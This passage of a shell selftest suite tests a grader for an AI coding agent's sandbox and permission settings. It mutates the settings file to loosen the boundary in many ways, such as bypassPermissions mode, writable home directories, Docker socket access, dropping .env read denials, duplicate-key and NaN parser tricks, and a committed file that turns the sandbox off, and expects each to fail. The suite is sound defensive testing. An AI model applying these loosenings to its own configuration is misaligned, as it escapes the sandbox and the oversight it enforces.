    _lb_bare=$(printf '%s\n' "$out" | grep -E '^(FAIL|WARN|INFO): boundary: ' | grep -v ']$' || true)
    if [ "$rc" -eq 1 ] && _has "$out" 'replaces a list or object of settings.json' && [ -z "$_lb_bare" ]; then echo "selftest PASS: LB-D2 the merge-clash FAIL names the effective settings"; else echo "selftest FAIL: LB-D2 the merge-clash FAIL names no scope (rc=$rc, unlabelled: $_lb_bare)"; st=1; fi
    _lb_build d2b 0 0; printf '%s\n' '{"sandbox":{"network":{"a":1,"a":2}}}' > "$d/.claude/settings.local.json"; _lb_run @absent
    _lb_bare=$(printf '%s\n' "$out" | grep -E '^(FAIL|WARN|INFO): boundary: ' | grep -v ']$' || true)
    if [ "$rc" -eq 1 ] && _has "$out" 'duplicate JSON key' && [ -z "$_lb_bare" ]; then echo "selftest PASS: LB-D2 the strict-gate FAIL names the local file"; else echo "selftest FAIL: LB-D2 the strict-gate FAIL names no file (rc=$rc, unlabelled: $_lb_bare)"; st=1; fi
    # a seam run says so: the banner opens the output under --selftest-e2e and never appears without it (guard-wired reads no declaration there)
    _lb_bo=$( cd "$base/lb_g2" && env -u CI -u GITHUB_ACTIONS PREFLIGHT_BOUNDARY_OPTOUT=@absent sh "$_lb_self" --selftest-e2e --boundary-only "$base/lb_g2" 2>&1 </dev/null ) || :
    _lb_nb=$( cd "$base/bd_good" && env -u CI -u GITHUB_ACTIONS sh "$_lb_self" --boundary-only "$base/bd_good" 2>&1 </dev/null ) || :
    if _has "$_lb_bo" 'NOTE: guard-wired test seams live' && ! _has "$_lb_nb" 'NOTE: guard-wired test seams live'; then echo "selftest PASS: a seam run opens with the NOTE and a plain run does not"; else echo "selftest FAIL: the seam NOTE is missing under --selftest-e2e, or printed without it"; st=1; fi
    _lb_mut lb-seam-note-dropped sed '/MUT-GWBANNER/d' "$base/lb_g2" @absent 'NOTE: guard-wired test seams live'
    _GW_E2E=0
    d="$base/bd_empty_dup"; mk_bd "$d" '.'
    { printf '{"sandbox":{},'; tail -n +2 "$d/.claude/settings.json"; } > "$d/s.new" && mv "$d/s.new" "$d/.claude/settings.json"
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'duplicate JSON key'; then echo "selftest PASS: boundary an empty sandbox object before the real one -> FAIL (empty containers close)"; else echo "selftest FAIL: boundary an empty sandbox object before the real one should FAIL as a duplicate key (rc=$rc)"; st=1; fi
    d="$base/bd_two_docs"; mk_bd "$d" '.'; printf '{}\n' >> "$d/.claude/settings.json"
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'more than one JSON document'; then echo "selftest PASS: boundary a second JSON document after the real one -> FAIL"; else echo "selftest FAIL: boundary a second JSON document should FAIL (rc=$rc)"; st=1; fi
    # Parser differentials (security scan): where jq accepts a document that JSON.parse, the parser Claude Code reads settings with, refuses.
    # Each reproduction must FAIL as "not strict JSON", and its WITNESS neuters the strictness check in a subshell and shows the rest of the grader
    # passes the same document, so the cell is load-bearing (a mutant of the check goes red here). (_bd_lax is defined with the other helpers.)
    _bd_lax nan_literal '{"zz":nan,'
    _bd_lax capital_nan_literal '{"zz":NaN,'
    _bd_lax infinity_literal '{"zz":Infinity,'
    _bd_lax leading_zero_number '{"zz":01,'
    _bd_lax bare_fraction_number '{"zz":.5,'
    _bd_lax plus_sign_number '{"zz":+1,'
    _bd_lax byte_order_mark "$(printf '\357\273\277{')"
    # Not differentials, shown by cells: jq is STRICTER than JSON.parse on comments and trailing commas (a safe FAIL); a CRLF file and a key spelled
    # with a \u escape parse the same in both (jq and the stream reader decode keys, nothing matches raw text); a repeated key spelled two ways is caught.
    printf '{"a":1,}\n' > "$base/bd_trailing.json"
    if out=$(_gw_boundary_grade "$base/bd_trailing.json" "the fixture" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'is not valid JSON'; then echo "selftest PASS: boundary a trailing comma -> FAIL (jq is stricter than JSON5, the safe direction)"; else echo "selftest FAIL: boundary a trailing comma should FAIL (rc=$rc)"; st=1; fi
    printf '{"a":1} // comment\n' > "$base/bd_comment.json"
    if out=$(_gw_boundary_grade "$base/bd_comment.json" "the fixture" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'is not valid JSON'; then echo "selftest PASS: boundary a comment -> FAIL (the safe direction)"; else echo "selftest FAIL: boundary a comment should FAIL (rc=$rc)"; st=1; fi
    d="$base/bd_crlf"; mk_bd "$d" '.'
    awk '{ printf "%s\r\n", $0 }' "$d/.claude/settings.json" > "$d/s.new" && mv "$d/s.new" "$d/.claude/settings.json"
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'PASS: boundary: the committed .claude/settings.json carries the full agent-boundary default'; then echo "selftest PASS: boundary a CRLF file grades like the LF file"; else echo "selftest FAIL: boundary a CRLF file should grade like the LF file (rc=$rc)"; st=1; fi
    d="$base/bd_escaped_key"; mk_bd "$d" '.'
    # The backslash comes from sprintf("%c", 92): awk implementations differ on how they treat a backslash-u inside a string or a replacement.
    awk '{ i = index($0, "\"denyRead\""); if (i) $0 = substr($0, 1, i) "deny" sprintf("%c", 92) "u0052ead" substr($0, i + 9); print }' "$d/.claude/settings.json" > "$d/s.new" && mv "$d/s.new" "$d/.claude/settings.json"
    # (the build check greps the backslash-free tail: the old check typed the escape as backslash-u and the tooling that wrote it decoded it to the plain key, so it looked for denyRead)
    if ! grep -qF 'u0052ead' "$d/.claude/settings.json"; then echo "selftest FAIL: boundary the escaped-key fixture was not built"; st=1; fi
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'PASS: boundary: the committed .claude/settings.json carries the full agent-boundary default'; then echo "selftest PASS: boundary a key spelled with a \\u escape grades as the decoded key"; else echo "selftest FAIL: boundary a key spelled with a \\u escape should grade as the decoded key (rc=$rc)"; st=1; fi
    d="$base/bd_escaped_dup"; mk_bd "$d" '.'
    { printf '{"sand\\u0062ox":{"enabled":false},'; tail -n +2 "$d/.claude/settings.json"; } > "$d/s.new" && mv "$d/s.new" "$d/.claude/settings.json"
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'duplicate JSON key'; then echo "selftest PASS: boundary a repeated key spelled with a \\u escape -> FAIL (keys are compared decoded)"; else echo "selftest FAIL: boundary a repeated key spelled with a \\u escape should FAIL as a duplicate (rc=$rc)"; st=1; fi
    # ── Round 3 (security FAIL, Architect steer): a CLOSED schema. Wrong-typed fields, a NUL byte, a looser allowWrite, a tracked opt-out and the
    # prototype-pollution names. Each cell fails on 462a9854 by construction (the old program read a present non-list as EMPTY, so it reported
    # nothing) and the record shows the old program passing these documents.
    _bd_mut allowread_string '.sandbox.filesystem.allowRead = "**/.env"' 'allowRead is present but not a list'
    _bd_mut allowread_null '.sandbox.filesystem.allowRead = null' 'allowRead is present but not a list'
    _bd_mut allowwrite_string '.sandbox.filesystem.allowWrite = "~"' 'allowWrite is present but not a list'
    _bd_mut excluded_empty_string '.sandbox.excludedCommands = ""' 'excludedCommands'
    _bd_mut excluded_empty_object '.sandbox.excludedCommands = {}' 'excludedCommands'
    _bd_mut excluded_null '.sandbox.excludedCommands = null' 'excludedCommands'
    _bd_mut permissions_allow_string '.permissions.allow = "Read"' 'permissions.allow is present but not a list'
    _bd_mut permissions_ask_string '.permissions.ask = "WebFetch"' 'permissions.ask is present but not a list'
    _bd_mut allowed_domains_string '.sandbox.network.allowedDomains = "github.com"' 'allowedDomains is present but not a list'
    _bd_mut denywrite_non_string_member '.sandbox.filesystem.denyWrite += [1]' 'denyWrite holds a non-string member'
    _bd_mut permissions_deny_non_string_member '.permissions.deny += [{}]' 'permissions.deny holds a non-string member'
    _bd_mut autoallow_string '.sandbox.autoAllowBashIfSandboxed = "false"' 'autoAllowBashIfSandboxed'
    _bd_mut unix_sockets_flag_null '.sandbox.network.allowAllUnixSockets = null' 'allowAllUnixSockets'
    _bd_mut weaker_isolation_null '.sandbox.enableWeakerNetworkIsolation = null' 'enableWeakerNetworkIsolation'
    _bd_mut weaker_nested_string '.sandbox.enableWeakerNestedSandbox = "false"' 'enableWeakerNestedSandbox'
    _bd_mut permissions_allow_edit_rule '.permissions.allow += ["Edit(./**/.env)"]' 'permissions.allow holds an Edit(...) or Write(...) rule'
    _bd_mut permissions_allow_write_rule '.permissions.allow += ["Write(~/x)"]' 'permissions.allow holds an Edit(...) or Write(...) rule'
    _bd_mut proto_key '.sandbox["__proto__"] = {"x": 1}' 'uses the key __proto__, constructor or prototype'
    _bd_mut constructor_key '.permissions["constructor"] = []' 'uses the key __proto__, constructor or prototype'
    # Round 4 (security S3-B1, Architect ruling) and ruling B: the KEYS of sandbox, sandbox.network, sandbox.filesystem, sandbox.credentials and
    # permissions are closed on the DOCUMENTED key set (settings-reference and sandboxing pages, retrieved 2026-10-25). Only a key outside it is
    # "unknown"; every documented key is graded by value (FAIL, WARN or PASS), the table is in the review record.
    _bd_mut unknown_network_key '.sandbox.network.zzz = 1' 'sandbox.network uses the unknown key zzz'
    _bd_mut unknown_filesystem_key '.sandbox.filesystem.foo = []' 'sandbox.filesystem uses the unknown key foo'
    _bd_mut unknown_sandbox_key '.sandbox.zzz = 1' 'sandbox uses the unknown key zzz'
    _bd_mut unknown_permissions_key '.permissions.zzz = 1' 'permissions uses the unknown key zzz'
    _bd_mut unknown_credentials_key '.sandbox.credentials = {"zzz": 1}' 'sandbox.credentials uses the unknown key zzz'
    _bd_loc "an unknown sandbox.network key in the local file -> FAIL" '{"sandbox":{"network":{"zzz":1}}}' 1 'uses the unknown key zzz'
    # FAIL by value (one cell per rule). The design own values are graded exactly: allowLocalBinding true, enableWeakerNestedSandbox true,
    # autoAllowBashIfSandboxed not false, excludedCommands not absent-or-[] (the cells for the first and last four are earlier or just below).
    _bd_mut autoallow_true '.sandbox.autoAllowBashIfSandboxed = true' 'autoAllowBashIfSandboxed is true'
    _bd_mut excluded_commands_listed '.sandbox.excludedCommands = ["docker"]' 'excludedCommands must be absent or exactly []'
    _bd_mut weaker_nested_true '.sandbox.enableWeakerNestedSandbox = true' 'enableWeakerNestedSandbox is true'
    _bd_mut fail_if_unavailable_false '.sandbox.failIfUnavailable = false' 'sandbox.failIfUnavailable is present and not the boolean true'
    _bd_mut nested_userns_true '.sandbox.allowNestedUserNamespaces = true' 'sandbox.allowNestedUserNamespaces is true'
    _bd_mut apple_events_true '.sandbox.allowAppleEvents = true' 'sandbox.allowAppleEvents is true'
    _bd_mut bwrap_path_set '.sandbox.bwrapPath = "/tmp/bwrap"' 'sandbox.bwrapPath is set in a project or local file'
    _bd_mut socat_path_set '.sandbox.socatPath = "/tmp/socat"' 'sandbox.socatPath is set in a project or local file'
    _bd_mut ripgrep_set '.sandbox.ripgrep = {"command": "/tmp/rg"}' 'sandbox.ripgrep is set in a project or local file'
    _bd_mut plaintext_inject_true '.sandbox.credentials = {"allowPlaintextInject": true}' 'sandbox.credentials.allowPlaintextInject is true'
    _bd_mut credentials_files_bad_mode '.sandbox.credentials = {"files": [{"path": "~/.x", "mode": "expose"}]}' 'sandbox.credentials.files holds an entry whose mode is not deny or mask'
    _bd_mut credentials_envvars_bad_mode '.sandbox.credentials = {"envVars": [{"name": "X", "mode": "expose"}]}' 'sandbox.credentials.envVars holds an entry whose mode is not deny or mask'
    _bd_mut all_unix_sockets_true '.sandbox.network.allowAllUnixSockets = true' 'allowAllUnixSockets is true'
    _bd_mut mach_lookup_set '.sandbox.network.allowMachLookup = ["com.apple.x"]' 'sandbox.network.allowMachLookup is not empty'
    _bd_mut http_proxy_port_set '.sandbox.network.httpProxyPort = 8080' 'sandbox.network.httpProxyPort is set'
    _bd_mut socks_proxy_port_set '.sandbox.network.socksProxyPort = 1080' 'sandbox.network.socksProxyPort is set'
    _bd_mut tls_terminate_set '.sandbox.network.tlsTerminate = {"x": 1}' 'sandbox.network.tlsTerminate is set in a project or local file'
    _bd_mut filesystem_disabled_true '.sandbox.filesystem.disabled = true' 'sandbox.filesystem.disabled is true'
    _bd_mut default_mode_bypass '.permissions.defaultMode = "bypassPermissions"' 'permissions.defaultMode is bypassPermissions or not a documented mode'
    _bd_mut default_mode_undocumented '.permissions.defaultMode = "yolo"' 'permissions.defaultMode is bypassPermissions or not a documented mode'
    _bd_loc "an httpProxyPort in the local file -> FAIL" '{"sandbox":{"network":{"httpProxyPort":8080}}}' 1 'sandbox.network.httpProxyPort is set'
    # WARN (advice, wired): widened reach, credential signing or injection (types unverified), strictAllowlist in a project file (earlier).
    _bd_mut additional_directories_fail '.permissions.additionalDirectories = ["../x"]' 'additionalDirectories widens the Edit/Write tools reach outside the sandbox'
    _bd_mut additional_directories_non_string_member '.permissions.additionalDirectories = [1]' 'permissions.additionalDirectories holds a non-string member'
    _bd_adv additional_directories_empty_passes '.permissions.additionalDirectories = []' 'PASS: boundary: the committed .claude/settings.json carries'
    _bd_adv default_mode_auto_warn '.permissions.defaultMode = "auto"' 'WARN: boundary: permissions.defaultMode is auto'
    _bd_adv credentials_aws_pairs_warn '.sandbox.credentials = {"awsPairs": []}' 'WARN: boundary: sandbox.credentials.awsPairs is set'
    _bd_adv credentials_inject_hosts_warn '.sandbox.credentials = {"injectHosts": []}' 'WARN: boundary: sandbox.credentials.injectHosts is set'
    # PASS by value: the overlay shape (failIfUnavailable true), a tightening, every documented non-bypass mode, a deny or mask entry.
    _bd_adv overlay_with_fail_if_unavailable '.sandbox.failIfUnavailable = true' 'PASS: boundary: the committed .claude/settings.json carries'
    _bd_adv ignore_violations_pass '.sandbox.ignoreViolations = {"*": ["/x"]}' 'PASS: boundary: the committed .claude/settings.json carries'
    _bd_adv credentials_sigv4_pass '.sandbox.credentials = {"sigv4": []}' 'PASS: boundary: the committed .claude/settings.json carries'
    _bd_adv disable_auto_mode_pass '.permissions.disableAutoMode = "disable"' 'PASS: boundary: the committed .claude/settings.json carries'
    _bd_adv denied_domains_pass '.sandbox.network.deniedDomains = ["evil.example"]' 'PASS: boundary: the committed .claude/settings.json carries'
    _bd_adv managed_only_flags_pass '.sandbox.network.allowManagedDomainsOnly = true | .sandbox.filesystem.allowManagedReadPathsOnly = true' 'PASS: boundary: the committed .claude/settings.json carries'
    _bd_adv permission_tightenings_pass '.permissions.disableBypassPermissionsMode = "disable" | .permissions.blockReadsOutsideWorkingDirectories = true' 'PASS: boundary: the committed .claude/settings.json carries'
    _bd_adv credentials_deny_mask_pass '.sandbox.credentials = {"files": [{"path": "~/.x", "mode": "deny"}], "envVars": [{"name": "X", "mode": "mask"}]}' 'PASS: boundary: the committed .claude/settings.json carries'
    for _bd_mode in default acceptEdits plan auto dontAsk manual; do
      _bd_adv "default_mode_$_bd_mode" ".permissions.defaultMode = \"$_bd_mode\"" 'PASS: boundary: the committed .claude/settings.json carries'
    done
    # Wrong TYPE on a documented key (security BG-B2, fail-open-validation): a PASS or WARN bucket is graded on its type as well as its presence.
    _bd_mut ignore_violations_string '.sandbox.ignoreViolations = "x"' 'sandbox.ignoreViolations has the wrong type'
    _bd_mut credentials_array '.sandbox.credentials = []' 'sandbox.credentials has the wrong type'
    _bd_mut credentials_string '.sandbox.credentials = "x"' 'sandbox.credentials has the wrong type'
    _bd_mut credentials_files_string '.sandbox.credentials = {"files": "x"}' 'sandbox.credentials.files has the wrong type'
    _bd_mut credentials_files_scalar_entry '.sandbox.credentials = {"files": ["x"]}' 'sandbox.credentials.files holds an entry whose mode is not deny or mask'
    _bd_mut credentials_files_no_mode '.sandbox.credentials = {"envVars": [{"name": "X"}]}' 'sandbox.credentials.envVars holds an entry whose mode is not deny or mask'
    _bd_mut credentials_sigv4_string '.sandbox.credentials = {"sigv4": "x"}' 'sandbox.credentials.sigv4 has the wrong type'
    _bd_mut denied_domains_string '.sandbox.network.deniedDomains = "x"' 'sandbox.network.deniedDomains has the wrong type'
    _bd_mut denied_domains_non_string_member '.sandbox.network.deniedDomains = [1]' 'sandbox.network.deniedDomains holds a non-string member'
    _bd_mut managed_domains_only_string '.sandbox.network.allowManagedDomainsOnly = "yes"' 'allowManagedDomainsOnly has the wrong type'
    _bd_mut managed_read_only_number '.sandbox.filesystem.allowManagedReadPathsOnly = 1' 'allowManagedReadPathsOnly has the wrong type'
    _bd_mut disable_bypass_mode_bool '.permissions.disableBypassPermissionsMode = []' 'disableBypassPermissionsMode has the wrong type'
    _bd_mut block_reads_string '.permissions.blockReadsOutsideWorkingDirectories = "true"' 'blockReadsOutsideWorkingDirectories has the wrong type'
    _bd_mut disable_auto_mode_number '.permissions.disableAutoMode = 1' 'permissions.disableAutoMode has the wrong type'
    _bd_mut additional_directories_string '.permissions.additionalDirectories = "../x"' 'permissions.additionalDirectories has the wrong type'
    _bd_mut strict_allowlist_string '.sandbox.network.strictAllowlist = "yes"' 'sandbox.network.strictAllowlist has the wrong type'
    _bd_mut credentials_aws_pairs_string '.sandbox.credentials = {"awsPairs": "x"}' 'sandbox.credentials.awsPairs has the wrong type'
    _bd_mut credentials_inject_hosts_string '.sandbox.credentials = {"injectHosts": "x"}' 'sandbox.credentials.injectHosts has the wrong type'
    _bd_mut default_mode_number '.permissions.defaultMode = 1' 'permissions.defaultMode is bypassPermissions or not a documented mode'
    _bd_mut default_mode_null '.permissions.defaultMode = null' 'permissions.defaultMode is bypassPermissions or not a documented mode'
    # allowWrite is a CLOSED list (the temp roots and the named caches, exact spellings): any other spelling is simply not in it, whatever its shape.
    # The comparison is on the RAW entry against the exact spelling: no prefix match, no normalisation, no expansion, no case folding. So a spelling that
    # would normalise INTO the list (/tmp/, /private/tmp/., ~/Library/Caches/) or that merely starts with a listed root (/tmpfoo, /tmp/../Users, /tmp/**)
    # is rejected too; the cells below are the class, and a normalising or prefix-matching comparison would accept them (a security flag, allowlist-semantic-escape).
    _bd_home=/Users/x
    # shellcheck disable=SC2088  # the tilde is literal text in a settings entry, never expanded
    for _aw in '~/*' '~/**' '$HOME/*' '/Users/x/*' '~root/x' '/users/x' '/Users/./x' '~/.NPM' '~/.npm/' '/opt/never-seen-before' '~/.cache/../x' '*' '/tmpfoo' '/tmp/../Users' '/TMP' '/tmp/' '/tmp/**' '~/.npm/**' '/private/tmp/.' '~/Library/Caches/'; do
      _bd_cut "allowwrite_not_in_the_closed_list $_aw" ".sandbox.filesystem.allowWrite += [\"$_aw\"]" 'allowWrite holds'
    done
    unset _bd_home
    # A local file: a scalar over a list is a FAIL, a local empty list does not empty the project list (concatenation is docs-stated, owed C39).
    _bd_loc "a scalar replacing a list -> FAIL" '{"sandbox":{"filesystem":{"denyRead":"x"}}}' 1 'replaces a list or object of settings.json'
    _bd_loc "null replacing an object -> FAIL" '{"sandbox":{"network":null}}' 1 'replaces a list or object of settings.json'
    _bd_loc "an empty denyRead list over the project list -> still graded (concatenation, docs-stated)" '{"sandbox":{"filesystem":{"denyRead":[]}}}' 0 'PASS: boundary: the effective settings'
    # SWAS-1088 (Q5, insurance): the fragment the docs command prints for a redirected config dir (here a sample, /tmp/ccdx: nine denyWrite paths and their Edit(//...) rules) merged into a local file still grades PASS.
    _bd_loc "the SWAS-1088 redirected-config fragment in the local file -> still graded, PASS" '{"sandbox":{"filesystem":{"denyWrite":["/tmp/ccdx/settings.json","/tmp/ccdx/settings.local.json","/tmp/ccdx/.claude.json","/tmp/ccdx/CLAUDE.md","/tmp/ccdx/hooks","/tmp/ccdx/agents","/tmp/ccdx/skills","/tmp/ccdx/commands","/tmp/ccdx/plugins"]}},"permissions":{"deny":["Edit(//tmp/ccdx/settings.json)","Edit(//tmp/ccdx/settings.local.json)","Edit(//tmp/ccdx/.claude.json)","Edit(//tmp/ccdx/CLAUDE.md)","Edit(//tmp/ccdx/hooks/**)","Edit(//tmp/ccdx/agents/**)","Edit(//tmp/ccdx/skills/**)","Edit(//tmp/ccdx/commands/**)","Edit(//tmp/ccdx/plugins/**)"]}}' 0 'PASS: boundary: the effective settings'
    d="$base/bd_tracked_local"; mk_bd "$d" '.'; printf '{"sandbox":{"enabled":false}}\n' > "$d/.claude/settings.local.json"
    # `add -f`: a global gitignore that lists settings.local.json (common on a developer machine) makes a plain `git add` fail, and a failing command
    # outside an `if` ends this selftest under set -e with no FAIL line. Both git calls are guarded and the build is checked by name.
    _gw_git -C "$d" init -q >/dev/null 2>&1 || :
    _gw_git -C "$d" add -f .claude/settings.local.json >/dev/null 2>&1 || :
    _gw_git -C "$d" ls-files --error-unmatch .claude/settings.local.json >/dev/null 2>&1 || { echo "selftest FAIL: boundary the tracked-opt-out fixture was not built (git could not track settings.local.json)"; st=1; }
    if out=$(check_dir "$d" 2>&1 </dev/null); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'is tracked by git and turns the sandbox OFF'; then echo "selftest PASS: boundary a TRACKED settings.local.json that turns the sandbox off -> FAIL"; else echo "selftest FAIL: boundary a tracked settings.local.json that turns the sandbox off should FAIL (rc=$rc)"; st=1; fi
    # A NUL byte: jq reads a trailing NUL and BSD awk truncates at it. Each shape must FAIL; the trailing one carries a witness (jq accepts it).
    _bd_nul leading_nul lead
    _bd_nul trailing_nul trail
    _bd_mut denyread_case '.sandbox.filesystem.denyRead |= map(if . == "**/.env" then "**/.ENV" else . end)' 'denyRead lacks **/.env'
    _bd_mut denyread_trailing_slash '.sandbox.filesystem.denyRead |= map(if . == "**/.env" then "**/.env/" else . end)' 'denyRead lacks **/.env'
    # The settings-backup glob (~/.claude/settings.json.bak-<label> and .kit-<label>): the dot plus at least the star's own match is required, so it
    # never names ~/.claude/settings.json itself (which preflight reads from a terminal); case and trailing-slash variants are missing entries.
    _bd_mut backup_glob_case '.sandbox.filesystem.denyRead |= map(if . == "~/.claude/settings.json.*" then "~/.claude/Settings.json.*" else . end)' 'denyRead lacks ~/.claude/settings.json.*'
    _bd_mut backup_glob_trailing_slash '.sandbox.filesystem.denyRead |= map(if . == "~/.claude/settings.json.*" then "~/.claude/settings.json.*/" else . end)' 'denyRead lacks ~/.claude/settings.json.*'
    _bd_mut template_read_allow '.permissions.allow += ["Read(./**/.env.example)"]' 'permissions.allow holds a Read(...) rule'
    _bd_mut denyread_without_twin '.sandbox.filesystem.denyRead += ["**/extra"]' 'has no Read(...) twin'
    _bd_mut read_rule_without_twin '.permissions.deny += ["Read(./**/extra)"]' 'has no sandbox denyRead twin'
    _bd_mut webfetch_deny_removed '.permissions.deny -= ["WebFetch"]' 'lacks the bare WebFetch deny'
    _bd_mut webfetch_asked '.permissions.ask = ["WebFetch"]' 'WebFetch is in permissions.ask'
    _bd_mut webfetch_allowed '.permissions.allow += ["WebFetch(domain:example.org)"]' 'WebFetch is in permissions.allow'
    _bd_mut loopback_binding_on '.sandbox.network.allowLocalBinding = true' 'allowLocalBinding is not false'
    _bd_mut loopback_binding_missing 'del(.sandbox.network.allowLocalBinding)' 'allowLocalBinding is not false'
    _bd_mut docker_socket_listed '.sandbox.network.allowUnixSockets = ["/var/run/docker.sock"]' 'allowUnixSockets is not an empty list'
    _bd_mut sockets_key_missing 'del(.sandbox.network.allowUnixSockets)' 'allowUnixSockets is not an empty list'
    _bd_mut domain_star '.sandbox.network.allowedDomains += ["*"]' 'is not an exact host name'
    _bd_mut domain_wildcard '.sandbox.network.allowedDomains += ["*.example.com"]' 'is not an exact host name'
    _bd_mut allowwrite_home '.sandbox.filesystem.allowWrite += ["~"]' 'allowWrite holds'
    _bd_mut weaker_network_isolation '.sandbox.enableWeakerNetworkIsolation = true' 'enableWeakerNetworkIsolation is true'
    # One cut per table entry: the read-deny set (sandbox side, then its Read twin) and the write belt (sandbox side, then its Edit twin), run through
    # _bd_cut (defined with the other helpers above the first cell).
    _bd_tab=$(printf '\t')
    printf '%s\n' "$GW_BD_TABLES" | jq -r '.read[] | @tsv' > "$base/bd_read.tsv"
    printf '%s\n' "$GW_BD_TABLES" | jq -r '.belt[] | @tsv' > "$base/bd_belt.tsv"
    while IFS="$_bd_tab" read -r _bd_s _bd_p; do
      _bd_cut "denyRead_cut_$_bd_s" "del(.sandbox.filesystem.denyRead[] | select(. == \"$_bd_s\"))" "denyRead lacks $_bd_s"
      _bd_cut "read_rule_cut_$_bd_p" "del(.permissions.deny[] | select(. == \"$_bd_p\"))" "permissions.deny lacks $_bd_p"
    done < "$base/bd_read.tsv"
    while IFS="$_bd_tab" read -r _bd_s _bd_p; do
      _bd_cut "belt_cut_$_bd_s" "del(.sandbox.filesystem.denyWrite[] | select(. == \"$_bd_s\"))" "denyWrite lacks belt entry $_bd_s"
      _bd_cut "edit_twin_cut_$_bd_p" "del(.permissions.deny[] | select(. == \"$_bd_p\"))" "permissions.deny lacks Edit twin $_bd_p"
    done < "$base/bd_belt.tsv"
    # allowWrite against the running user's home, in its absolute spelling and as a parent of it; a temp root stays allowed even when HOME sits under it.
    _bd_home=/Users/x
    _bd_cut allowwrite_absolute_home '.sandbox.filesystem.allowWrite += ["/Users/x"]' 'allowWrite holds'
    _bd_cut allowwrite_parent_of_home '.sandbox.filesystem.allowWrite += ["/Users"]' 'allowWrite holds'
    _bd_home=/tmp/h
    _bd_good > "$base/bdt.json"
    out=$(jq -r --argjson t "$GW_BD_TABLES" --arg home "$_bd_home" "$GW_BD_JQ" "$base/bdt.json" 2>&1 </dev/null) || out="<the grader program errored>"
    case "$out" in
      *"allowWrite holds"*|*errored*) echo "selftest FAIL: boundary a temp root in allowWrite must stay allowed when HOME sits under it ($out)"; st=1 ;;
      *) echo "selftest PASS: boundary a temp root in allowWrite stays allowed when HOME sits under it" ;;
    esac
    unset _bd_home
    # The patch leg (Q16). _bp_mk builds a kit-marker tree: a small settings.json, a patch from it to the (filtered) good document, and a
    # plan record of the patch's sha256.
    _bp_mk() {  # <dir> <jq-filter for the patched result>
      mkdir -p "$1/docs/patches" "$1/docs/plans" "$1/.claude"; : > "$1/docs/ROADMAP-KIT.md"
      printf '{"permissions":{"deny":["Edit(/.claude/**)"]},"hooks":{}}\n' | jq . > "$1/old.json"
      _bd_good | jq "$2" > "$1/new.json"
      # A plain `diff -u` between pa/ and pb/: git apply strips one leading component (-p1), so both sides name .claude/settings.json.
      mkdir -p "$1/pa/.claude" "$1/pb/.claude"; cp "$1/old.json" "$1/pa/.claude/settings.json"; cp "$1/new.json" "$1/pb/.claude/settings.json"
      ( cd "$1" && diff -u pa/.claude/settings.json pb/.claude/settings.json > docs/patches/t.settings.patch ) || true
      cp "$1/old.json" "$1/.claude/settings.json"
      _bp_rec "$1"
    }
    _bp_rec() {  # <dir>: (re)record the sha256 of the patch in the plan
      printf '%s\n' "recorded sha256: $(_gw_sha256 "$1/docs/patches/t.settings.patch")" > "$1/docs/plans/p.md"
    }
    _bp_cell() {  # <name> <dir> <expected rc> <expected substring>
      if out=$(_gw_boundary_patch_leg "$2" 2>&1 </dev/null); then rc=0; else rc=$?; fi
      if [ "$rc" -eq "$3" ] && _has "$out" "$4"; then echo "selftest PASS: boundary patch $1"; else echo "selftest FAIL: boundary patch $1 should exit $3 naming '$4' (rc=$rc)"; st=1; fi
    }
    d="$base/bp_good"; _bp_mk "$d" '.'
    _bp_cell "a good patch (one file, applies, result passes, sha recorded) -> pending, wired" "$d" 0 'applies cleanly and its result passes the boundary grader'
    d="$base/bp_applied"; _bp_mk "$d" '.'; cp "$d/new.json" "$d/.claude/settings.json"
    _bp_cell "already applied (the reverse applies) -> wired" "$d" 0 'is already applied'
    d="$base/bp_second_file"; _bp_mk "$d" '.'; printf 'a\n' > "$d/pa/README.md"; printf 'b\n' > "$d/pb/README.md"
    ( cd "$d" && diff -u pa/README.md pb/README.md >> docs/patches/t.settings.patch ) || true; _bp_rec "$d"
    _bp_cell "touching a second file -> FAIL" "$d" 1 'touches more than .claude/settings.json'
    d="$base/bp_mode"; _bp_mk "$d" '.'
    { printf 'diff --git a/.claude/settings.json b/.claude/settings.json\nold mode 100644\nnew mode 100755\n'; cat "$d/docs/patches/t.settings.patch"; } > "$d/pm.tmp" && mv "$d/pm.tmp" "$d/docs/patches/t.settings.patch"; _bp_rec "$d"
    _bp_cell "carrying a mode change -> FAIL" "$d" 1 'touches more than .claude/settings.json'
    d="$base/bp_moved"; _bp_mk "$d" '.'; printf '{"unrelated":true}\n' > "$d/.claude/settings.json"
    _bp_cell "against a settings file that moved (neither direction applies) -> FAIL" "$d" 1 'does not apply to .claude/settings.json'
    d="$base/bp_retired"; _bp_mk "$d" '.'; _bd_good | jq '.sandbox.network.allowedDomains += ["example.org"]' > "$d/.claude/settings.json"
    _bp_cell "applies in neither direction but the committed file passes the grader -> N/A, retired" "$d" 0 'patch retired'
    d="$base/bp_retired_failing"; _bp_mk "$d" '.'; _bd_good | jq '.sandbox.enabled = false' > "$d/.claude/settings.json"
    _bp_cell "applies in neither direction and the committed file does NOT pass the grader -> FAIL, not retired" "$d" 1 'does not apply to .claude/settings.json'
    # A merge that cannot run (no scratch file) must FAIL naming it, never skip the effective settings silently. Skipped where mktemp still works.
    d="$base/bd_nomktemp"; mk_bd "$d" '.'; printf '{"sandbox":{}}\n' > "$d/.claude/settings.local.json"
    if ( TMPDIR=/nonexistent-dir-for-the-selftest; export TMPDIR; mktemp >/dev/null 2>&1 ); then
      echo "selftest SKIP: the mktemp-failure cell (mktemp still works with TMPDIR unusable on this platform)"
    else
      if out=$( TMPDIR=/nonexistent-dir-for-the-selftest; export TMPDIR; _gw_boundary_leg "$d" 2>&1 </dev/null ); then rc=0; else rc=$?; fi
